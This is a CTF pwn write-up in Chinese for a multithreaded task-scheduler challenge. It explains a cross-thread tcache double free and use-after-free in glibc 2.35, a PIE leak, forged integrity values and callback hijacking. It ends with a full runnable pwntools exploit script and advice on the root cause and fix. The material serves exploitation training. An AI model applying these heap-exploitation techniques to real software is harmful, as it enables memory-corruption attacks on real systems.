# 夜班调度中心 Writeup

## 一、题目信息

- 类型：Pwn
- 附件：`asyncq.zip`。压缩包内包含 `asyncq`（64 位 PIE 可执行文件，Full RELRO、Canary、NX、FORTIFY，带 IBT/SHSTK 标记），以及 glibc 2.35 的 `libc.so.6` 与 `ld-linux-x86-64.so.2`。程序是一个带工作线程的异步任务调度器，菜单提供 submit、cancel、worker-drain、inspect、revise-task、revise-permit、worker-fire、audit-task、audit-permit 等操作。
- 题目描述：夜班调度中心仍在处理积压的作业，但部分任务始终无法正常完成。请接管调度终端并取得 flag。
- 目标：利用调度器的状态机与堆对象管理缺陷，触发工作线程中的回调函数读取 `/home/ctf/flag`，得到 flag 格式为 `flag{xxx}`，题目地址为 `xxx.xxx.xxx.xxx`。
- 环境与工具：WSL2（Linux 6.x）、Python 3、pwntools、gdb、objdump、checksec。
- 解题用时：约 15 分钟。

## 二、解题过程

**1. 信息收集。** 程序主线程解析菜单并操作全局状态机，工作线程从条件变量队列中取操作码执行：1 为 submit 的提交门控，2 为 worker-drain，3 为 worker-fire，4 为退出。每次 submit 会分配一个 0x28 字节的 task 对象和一个 0x38 字节的 permit/audit 对象，并把指针写入两组表：0x92e0/0x91e0（live 表）以及 0x9260/0x9160（重复表）。全局状态位于 0x9054，代次计数位于 0x9040，进程基数混合种子位于 0x9048。inspect 会打印 task 偏移 0x20 处的回调指针（以 `x ^ (x >> 17)` 编码）；audit-task 与 audit-permit 分别通过重复表读取 task[0] 与 permit[0]。

**2. 漏洞识别。** cancel 只清零 live 表（0x92e0/0x91e0）并释放 task、permit，但重复表（0x9260/0x9160）仍保留悬空指针，因此 audit-task / audit-permit 可对已释放对象进行读出。进一步地，cancel 在主线程把 task、permit 释放进主线程 tcache；worker-drain 在工作线程对同一对指针再次 free，然后立即 malloc 相同大小，从工作线程 tcache 中取回同一对块。glibc 2.35 的 tcache 重复释放检测只扫描当前线程的 tcache 链表，工作线程的 tcache 中不存在这两个块，因此跨线程 double free 能通过。此时 task/permit 同时被工作线程全局 0x9138/0x9128 与主线程 tcache 引用，形成双重分配：worker-drain 成功后状态为 3，代次加一。随后主线程 submit 从 tcache 取回同一对地址，工作线程看到状态为 3 且 p/q 与 0x9138/0x9128 相同，便把状态推进到 4。worker-fire 还要求代次大于 2，所以需要重复 submit→cancel→worker-drain 三轮，使代次达到 3。

状态为 4 时，submit 会对 p[0x18] 与 q[8] 做 XOR 破坏（分别是 ticket 与 permit 校验值），导致直接 fire 失败。但 revise-task 与 revise-permit 允许在 live 表有效时写入 p+8 起的 0x20 字节以及 permit 起始的 0x38 字节，因此可以重新伪造全部完整性校验值。fire 依次校验 ticket、permit、attestation，最后将 p[0x20] 处的编码指针解码并调用；该回调要求全局 in-callback 标志（0x9050）为 1、状态为 5，工作线程在调用前正好会设置这两个条件。

**3. 利用验证。** 泄露 PIE 基址：inspect 打印的 p[0x20] 为 `enc(base+0x14de)`，使用逆变换 `dec(y)=y^(y>>17)^(y>>34)^(y>>51)` 还原得到 `base+0x14de`。此后用 audit-permit 读出 permit[0] 的校验值，结合已知的代次 3、任务 id、PIE 基址反推 permit 所在页号；task 与 permit 是同一页内相邻的 0x30/0x40 块，故二者页号相同。设 `G=(base+0x9048)>>12`，则：

- ticket：`p[0x18] = 0x2545f4914f6cdd1d*gen ^ G ^ p_page ^ 0x9e3779b185ebca87*id ^ 0x517cc1b727220a95`
- permit[0]：`q[0] = 0x6a09e667f3bcc909*gen ^ G ^ q_page ^ 0x94d049bb133111eb*id ^ 0x243f6a8885a308d3`
- permit[8]：`q[8] = q[0] ^ 0x9e3779b185ebca87*id ^ 0xd1b54a32d192ed03`
- 随后按程序内的 0x800 轮混合函数计算 F1、F2、F3、F4，依次写入 p[8]、q[0x10]、q[0x18]、q[0x20]。

最后把 p[0x20] 写为 `enc(base+0x1b0c)`（读取 flag 的回调函数），把 q[0x30] 写为 `enc(base+0x145b)`。注意 q[0x30] 的校验目标不是常数 0x145b，而是工作线程通过 RIP 相对 LEA 计算出的代码地址编码值。写入完成后发送 worker-fire，工作线程校验通过并把 id 作为参数调用回调，成功在本地测试 flag 文件上读回内容；随后对远端复现，读到 `flag{xxx}`。

**4. 绕过与提权（如有）。** 本题的关键绕过包括：利用跨线程 tcache 释放绕过 glibc 2.35 的 tcache double-free 检测；通过三轮 drain 把代次推过 fire 要求的阈值；在状态为 4 时 submit 会破坏校验值，使用 revise-task/revise-permit 在 live 表仍有效时重写校验字段；把 q[0x30] 的期望值按编码后的真实地址填写，而不是按小的立即数填写；把回调指针编码为 `enc(base+0x1b0c)`，利用 worker-fire 内的逆变换把它还原为目标函数。

**5. 获取 flag。** 发送 worker-fire 后，工作线程把状态置为 5 并设置 in-callback 标志，随后调用 `base+0x1b0c`。该函数以任务 id（非零）作为参数，打开 `/home/ctf/flag` 并把内容输出到标准输出，最终得到 `flag{xxx}`。

**6. 根因与修复。** 根因是对象所有权与状态机设计不一致：cancel 释放对象后未清理所有别名表，worker-drain 又对同一对对象再次释放并重新分配，造成跨线程 UAF/双重分配；完整性字段依赖地址与代次生成，但存储在校验前可被 revise 接口任意重写；回调指针也保存在可写对象中。修复上应清理全部指针别名、建立唯一所有权、禁止跨线程重复释放、在 revise 后重新执行严格校验，并把回调指针与校验数据放入只读或带认证的结构中。

## 三、完整EXP（可直接运行）

运行方式：

```text
python3 exp.py xxx.xxx.xxx.xxx
```

EXP 说明：依赖 pwntools 与 Python 3。连接使用 `remote(host, 9999, ssl=True)`，各菜单操作均带 5～8 秒超时，不做高并发或大规模爆破；脚本按固定状态机顺序执行三轮 submit/cancel/worker-drain 并完成一次 worker-fire，标准输出中的 `FLAG:` 后即为题目 flag。

完整 EXP 代码：

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
import re, sys, time
from pwn import *

context.log_level = 'info'
context.arch = 'amd64'

MASK = (1 << 64) - 1
K1 = 0x9e3779b185ebca87
C2545 = 0x2545f4914f6cdd1d
C517C = 0x517cc1b727220a95
C6A09 = 0x6a09e667f3bcc909
C94D = 0x94d049bb133111eb
C243F = 0x243f6a8885a308d3
CD1B = 0xd1b54a32d192ed03


def rol64(x, n):
    x &= MASK
    return ((x << n) | (x >> (64 - n))) & MASK


def F(a, b, c):
    x = a & MASK
    y = b & MASK
    acc = c & MASK
    for i in range(0x800):
        r = rol64((i ^ y) & MASK, (i % 29) + 1)
        t = (r + x) & MASK
        t ^= t >> 31
        x = (t * K1) & MASK
        u = (x + acc) & MASK
        u ^= y
        y = rol64(u, 17)
        acc = (acc + CD1B) & MASK
    return (x ^ y) & MASK


def enc(x):
    x &= MASK
    return (x ^ (x >> 17)) & MASK


def dec(y):
    y &= MASK
    return (y ^ (y >> 17) ^ (y >> 34) ^ (y >> 51)) & MASK


def recv_menu(p, timeout=6):
    return p.recvuntil(b'0 quit\n', timeout=timeout)


def submit(p, tid):
    p.sendline(b'1')
    p.recvuntil(b'id: ', timeout=5)
    p.sendline(str(tid).encode())
    return recv_menu(p)


def cancel(p, tid):
    p.sendline(b'2')
    p.recvuntil(b'id: ', timeout=5)
    p.sendline(str(tid).encode())
    return recv_menu(p)


def drain(p):
    p.sendline(b'3')
    return recv_menu(p)


def inspect_task(p, tid):
    p.sendline(b'4')
    p.recvuntil(b'id: ', timeout=5)
    p.sendline(str(tid).encode())
    return recv_menu(p)


def revise_task(p, tid, data):
    p.sendline(b'5')
    p.recvuntil(b'id: ', timeout=5)
    p.sendline(str(tid).encode())
    p.recvuntil(b'length: ', timeout=5)
    p.sendline(str(len(data)).encode())
    p.recvuntil(b'hex: ', timeout=5)
    p.sendline(data.hex().encode())
    return recv_menu(p)


def revise_permit(p, tid, data):
    p.sendline(b'6')
    p.recvuntil(b'id: ', timeout=5)
    p.sendline(str(tid).encode())
    p.recvuntil(b'length: ', timeout=5)
    p.sendline(str(len(data)).encode())
    p.recvuntil(b'hex: ', timeout=5)
    p.sendline(data.hex().encode())
    return recv_menu(p)


def audit_task(p, tid):
    p.sendline(b'8')
    p.recvuntil(b'id: ', timeout=5)
    p.sendline(str(tid).encode())
    return recv_menu(p)


def audit_permit(p, tid):
    p.sendline(b'9')
    p.recvuntil(b'id: ', timeout=5)
    p.sendline(str(tid).encode())
    return recv_menu(p)


def fire(p, timeout=8):
    p.sendline(b'7')
    return p.recvuntil(b'0 quit\n', timeout=timeout)


def exploit(p, tid=1):
    recv_menu(p)
    # 3 drain cycles: counter 0 -> 1 -> 2 -> 3, state ends at 3
    for _ in range(3):
        submit(p, tid)
        cancel(p, tid)
        drain(p)
    # final submit: worker gate sees state==3 and matching p/q -> state=4
    submit(p, tid)

    # leak PIE base from p->callback stored as enc(base+0x14de)
    r = inspect_task(p, tid)
    m = re.search(rb'callback=(0x[0-9a-fA-F]+)', r)
    if not m:
        raise RuntimeError('inspect leak failed: %r' % r)
    cb_enc = int(m.group(1), 16)
    cb = dec(cb_enc)
    base = cb - 0x14de
    log.info('callback enc=%#x dec=%#x base=%#x', cb_enc, cb, base)

    # leak q[0] (permit hash) for the final submit
    r = audit_permit(p, tid)
    m = re.search(rb'permit-stale=([0-9a-fA-F]{16})', r)
    if not m:
        raise RuntimeError('permit leak failed: %r' % r)
    q0_hash = int(m.group(1), 16)
    counter = 3
    log.info('q0_hash=%#x', q0_hash)

    # derive page numbers from the hash formula
    r15 = ((base + 0x9048) >> 12) & MASK
    S = (r15 ^ C6A09) & MASK
    q_page = (q0_hash ^ ((C6A09 * counter) & MASK) ^ r15 ^
              ((C94D * tid) & MASK) ^ C243F) & MASK
    p_page = q_page  # p and q are consecutive 0x30/0x40 chunks in one page
    log.info('r15=%#x S=%#x q_page=%#x p_page=%#x', r15, S, q_page, p_page)

    ticket = (((C2545 * counter) & MASK) ^ r15 ^ p_page ^
              ((K1 * tid) & MASK) ^ C517C) & MASK
    q0 = (((C6A09 * counter) & MASK) ^ r15 ^ q_page ^
          ((C94D * tid) & MASK) ^ C243F) & MASK
    q8 = (q0 ^ ((K1 * tid) & MASK) ^ CD1B) & MASK

    r14 = (((C517C * counter) & MASK) ^ (tid ^ r15) ^ p_page ^
           ((q_page << 7) & MASK)) & MASK
    F1 = F(r14, (p_page ^ S) & MASK, C243F)
    F2 = F((q_page ^ F1) & MASK, (r14 ^ F1) & MASK, 0x13198a2e03707344)
    F3 = F((p_page ^ F2) & MASK, (q_page ^ F1) & MASK, 0xa4093822299f31d0)
    F4 = F((F2 ^ F3) & MASK, (r14 ^ F1) & MASK, 0x082efa98ec4e6c89)
    target = (base + 0x1b0c) & MASK
    log.info('ticket=%#x q0=%#x q8=%#x F1=%#x target=%#x', ticket, q0, q8, F1, target)

    task_payload = b''.join(x.to_bytes(8, 'little') for x in
                            [F1, 0, ticket, enc(target)])
    permit_payload = b''.join(x.to_bytes(8, 'little') for x in
                              [q0, q8, F2, F3, F4, 0, enc((base + 0x145b) & MASK)])
    revise_task(p, tid, task_payload)
    revise_permit(p, tid, permit_payload)

    r = fire(p)
    log.info('fire response: %r', r)
    return r


def main():
    if len(sys.argv) < 2:
        print('usage: python3 exp.py xxx.xxx.xxx.xxx')
        return
    host = sys.argv[1]
    p = remote(host, 9999, ssl=True, timeout=6)
    try:
        out = exploit(p)
    finally:
        try:
            p.close()
        except Exception:
            pass
    m = re.search(rb'flag\{[^}\r\n]+\}', out)
    if m:
        print('FLAG:', m.group(0).decode())
    else:
        print('NO FLAG IN OUTPUT')


if __name__ == '__main__':
    main()
```
